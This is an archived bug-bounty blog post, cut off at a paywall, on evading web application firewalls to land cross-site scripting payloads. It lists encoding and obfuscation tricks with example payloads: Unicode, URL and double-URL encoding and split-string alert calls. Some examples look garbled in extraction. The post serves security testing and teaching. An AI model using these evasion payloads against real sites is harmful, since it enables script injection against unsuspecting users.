# Beyond Simple Alerts

- **Source URL:** https://lopseg.medium.com/beyond-simple-alerts-techniques-for-evading-waf-and-achieving-xss-success-4409a5bd2ee0?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251008222156/https://lopseg.medium.com/beyond-simple-alerts-techniques-for-evading-waf-and-achieving-xss-success-4409a5bd2ee0
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4797 (id 4797)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
Member-only story

# Beyond Simple Alerts: Techniques for Evading WAF and Achieving XSS Success

TL;DR

If you’re looking for ready-made payloads, go to the end of this blogpost, where I include some interesting ones.

**Using encoding to Bypass String Checks**

To bypass common string checks, you can use Unicode encoding on JSON objects. This can help hide the payload in ways not recognized by WAF.

Example:

JavaScript:\u000aalert(‘Test’)


**HTML Encoding in XSS Payloads**

Example:

\<salert(‘XSS’);\</script>


**URL Encoding to bypass WAF**

Example:

GET /vulnerable?param=%61lert(%22%22)


**Double URL Encoding to Confuse WAFs**

Example:

%253Cscript%253Ealert(%2527XSS%2527)%253C/script%253E


## Stop using just “alert()”

1\. Using Constructors and Prototype:


new Function(‘al’ + ‘ert’)(1)


2\. Regular Expression and String Match:


/al/.source+/ert/.source/\[‘split’\](/a/).join(‘’)(1)


3\. Creating…
